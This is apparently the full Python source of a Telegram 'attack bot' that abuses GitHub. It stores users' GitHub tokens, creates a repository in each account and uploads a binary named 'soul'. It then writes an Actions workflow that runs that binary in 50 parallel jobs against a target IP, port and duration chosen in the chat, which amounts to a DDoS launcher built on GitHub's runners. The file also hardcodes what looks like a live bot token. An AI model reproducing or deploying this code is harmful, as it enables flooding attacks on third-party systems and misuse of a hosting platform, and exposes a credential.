import os
import json
import asyncio
import time
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
from github import Github, GithubException

# Bot Configuration
BOT_TOKEN = "8282251044:AAF8wIdi-_k67u7xQj7NY3jvci--vygo-cI"
OWNER_USER_ID = 1142941763

# Storage files
TOKENS_FILE = "tokens.json"
USERS_FILE = "users.json"

# Initialize storage
def init_storage():
    if not os.path.exists(TOKENS_FILE):
        with open(TOKENS_FILE, 'w') as f:
            json.dump({"tokens": []}, f)
    
    if not os.path.exists(USERS_FILE):
        with open(USERS_FILE, 'w') as f:
            json.dump({"users": [OWNER_USER_ID]}, f)

# Load tokens
def load_tokens():
    with open(TOKENS_FILE, 'r') as f:
        return json.load(f)["tokens"]

# Save tokens
def save_tokens(tokens):
    with open(TOKENS_FILE, 'w') as f:
        json.dump({"tokens": tokens}, f)

# Load users
def load_users():
    with open(USERS_FILE, 'r') as f:
        return json.load(f)["users"]

# Save users
def save_users(users):
    with open(USERS_FILE, 'w') as f:
        json.dump({"users": users}, f)

# Check if user is authorized
def is_authorized(user_id):
    users = load_users()
    return user_id in users

def create_shubh7h_repo(token):
    try:
        g = Github(token)
        user = g.get_user()
        
        try:
            repo = user.get_repo("SHUBH7H")
            return repo
        except GithubException:
            repo = user.create_repo("SHUBH7H", private=False, auto_init=True)
            return repo
    except Exception as e:
        print(f"Repo error: {e}")
        return None

def update_workflow_and_trigger(token, ip, port, attack_time):
    try:
        g = Github(token)
        user = g.get_user()
        repo = user.get_repo("SHUBH7H")
        
        # TUMHARA EXACT YML
        yml_content = f"""name: Run Soul 50x

on: [push]

jobs:
  soul:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        n: [1,2,3,4,5,6,7,8,9,10,
            11,12,13,14,15,16,17,18,19,20,
            21,22,23,24,25,26,27,28,29,30,
            31,32,33,34,35,36,37,38,39,40,
            41,42,43,44,45,46,47,48,49,50]
    steps:
      - uses: actions/checkout@v3
      - run: chmod +x *
      - run: sudo ./soul {ip} {port} {attack_time}
"""
        
        # Ek hi commit mein YML update karo aur README bhi update karo
        # Isse sirf 1 workflow run hoga
        commit_message = f"Attack {ip}:{port} for {attack_time}s"
        
        # Pehle YML update/create karo
        workflow_path = ".github/workflows/main.yml"
        try:
            # Check if workflow directory exists
            try:
                repo.get_contents(".github/workflows")
            except:
                repo.create_file(".github/workflows/.gitkeep", "Create workflows", "")
            
            # Update or create workflow
            try:
                contents = repo.get_contents(workflow_path)
                repo.update_file(contents.path, commit_message, yml_content, contents.sha)
                print(f"✅ Workflow updated for {user.login}")
            except:
                repo.create_file(workflow_path, commit_message, yml_content)
                print(f"✅ Workflow created for {user.login}")
            
            return True
            
        except Exception as e:
            print(f"Workflow error: {e}")
            return False
            
    except Exception as e:
        print(f"Error: {e}")
        return False

def upload_binary_to_repo(token, binary_content):
    try:
        g = Github(token)
        user = g.get_user()
        repo = user.get_repo("SHUBH7H")
        
        try:
            contents = repo.get_contents("soul")
            repo.update_file(contents.path, "Update binary", binary_content, contents.sha)
        except:
            repo.create_file("soul", "Add binary", binary_content)
        
        return True
    except Exception as e:
        print(f"Upload error: {e}")
        return False

# Telegram bot commands
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    await update.message.reply_text(
        "🤖 Welcome to SHUBH7H Attack Bot!\n\n"
        "Available commands:\n"
        "/token - Add GitHub token\n"
        "/attack ip port time - Start attack\n"
        "/addbinary - Upload binary file\n"
        "/add user_id - Add user\n"
        "/remove user_id - Remove user\n"
        "/users - List authorized users\n"
        "/tokens - List stored tokens"
    )

async def add_token(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    if not context.args:
        await update.message.reply_text("Please provide a GitHub token: /token YOUR_GITHUB_TOKEN")
        return
    
    token = context.args[0]
    tokens = load_tokens()
    
    if token in tokens:
        await update.message.reply_text("⚠️ This token is already added!")
        return
    
    try:
        g = Github(token)
        user = g.get_user()
        
        repo = create_shubh7h_repo(token)
        if repo:
            tokens.append(token)
            save_tokens(tokens)
            await update.message.reply_text(f"✅ Token added! Welcome {user.login}")
        else:
            await update.message.reply_text("❌ Failed to create repo!")
    except Exception as e:
        await update.message.reply_text(f"❌ Invalid token: {str(e)}")

async def list_tokens(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    tokens = load_tokens()
    if not tokens:
        await update.message.reply_text("No tokens added yet!")
        return
    
    message = f"🔑 Stored Tokens ({len(tokens)}):\n\n"
    for i, token in enumerate(tokens, 1):
        try:
            g = Github(token)
            user = g.get_user()
            message += f"{i}. {user.login}\n"
        except:
            message += f"{i}. ❌ Invalid\n"
    
    await update.message.reply_text(message)

async def add_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_USER_ID:
        await update.message.reply_text("❌ Only owner can add users!")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: /add USER_ID")
        return
    
    try:
        user_id = int(context.args[0])
        users = load_users()
        
        if user_id in users:
            await update.message.reply_text("⚠️ User already added!")
            return
        
        users.append(user_id)
        save_users(users)
        await update.message.reply_text(f"✅ User {user_id} added successfully!")
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID!")

async def remove_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_USER_ID:
        await update.message.reply_text("❌ Only owner can remove users!")
        return
    
    if not context.args:
        await update.message.reply_text("Usage: /remove USER_ID")
        return
    
    try:
        user_id = int(context.args[0])
        users = load_users()
        
        if user_id == OWNER_USER_ID:
            await update.message.reply_text("❌ Cannot remove owner!")
            return
        
        if user_id not in users:
            await update.message.reply_text("❌ User not found!")
            return
        
        users.remove(user_id)
        save_users(users)
        await update.message.reply_text(f"✅ User {user_id} removed successfully!")
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID!")

async def list_users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    users = load_users()
    message = "👥 Authorized Users:\n\n"
    for user_id in users:
        status = "👑 Owner" if user_id == OWNER_USER_ID else "👤 User"
        message += f"{status}: {user_id}\n"
    
    await update.message.reply_text(message)

async def add_binary(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    tokens = load_tokens()
    if not tokens:
        await update.message.reply_text("❌ No GitHub tokens added! Use /token first.")
        return
    
    await update.message.reply_text("📤 Please send the binary file...")

async def handle_binary(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    if not update.message.document:
        await update.message.reply_text("❌ Please send a file!")
        return
    
    file = await update.message.document.get_file()
    file_path = f"temp_{update.message.document.file_name}"
    await file.download_to_drive(file_path)
    
    with open(file_path, 'rb') as f:
        binary_content = f.read()
    
    os.remove(file_path)
    
    tokens = load_tokens()
    success_count = 0
    failed_count = 0
    
    await update.message.reply_text("🔄 Uploading binary...")
    
    for token in tokens:
        if upload_binary_to_repo(token, binary_content):
            success_count += 1
        else:
            failed_count += 1
    
    await update.message.reply_text(
        f"✅ Upload completed!\nSuccess: {success_count}\nFailed: {failed_count}"
    )

async def start_attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("❌ You are not authorized to use this bot!")
        return
    
    if len(context.args) != 3:
        await update.message.reply_text("❌ Usage: /attack IP PORT TIME")
        return
    
    ip, port, attack_time = context.args
    tokens = load_tokens()
    
    if not tokens:
        await update.message.reply_text("❌ No GitHub tokens added! Use /token first.")
        return
    
    await update.message.reply_text("🔄 Starting attack...")
    
    success_count = 0
    failed_count = 0
    
    for token in tokens:
        try:
            g = Github(token)
            user = g.get_user()
            
            if update_workflow_and_trigger(token, ip, port, attack_time):
                success_count += 1
            else:
                failed_count += 1
                
        except Exception as e:
            failed_count += 1
            print(f"Attack error: {e}")
    
    await update.message.reply_text(
        f"🎯 Attack launched!\nTarget: {ip}:{port}\nTime: {attack_time}s\n"
        f"✅ Successful: {success_count}\n❌ Failed: {failed_count}"
    )

# Main function
def main():
    init_storage()
    
    application = Application.builder().token(BOT_TOKEN).build()
    
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("token", add_token))
    application.add_handler(CommandHandler("tokens", list_tokens))
    application.add_handler(CommandHandler("add", add_user))
    application.add_handler(CommandHandler("remove", remove_user))
    application.add_handler(CommandHandler("users", list_users))
    application.add_handler(CommandHandler("addbinary", add_binary))
    application.add_handler(CommandHandler("attack", start_attack))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_binary))
    
    print("🤖 SHUBH7H Bot is running...")
    print(f"👑 Owner ID: {OWNER_USER_ID}")
    application.run_polling()

if __name__ == "__main__":
    main()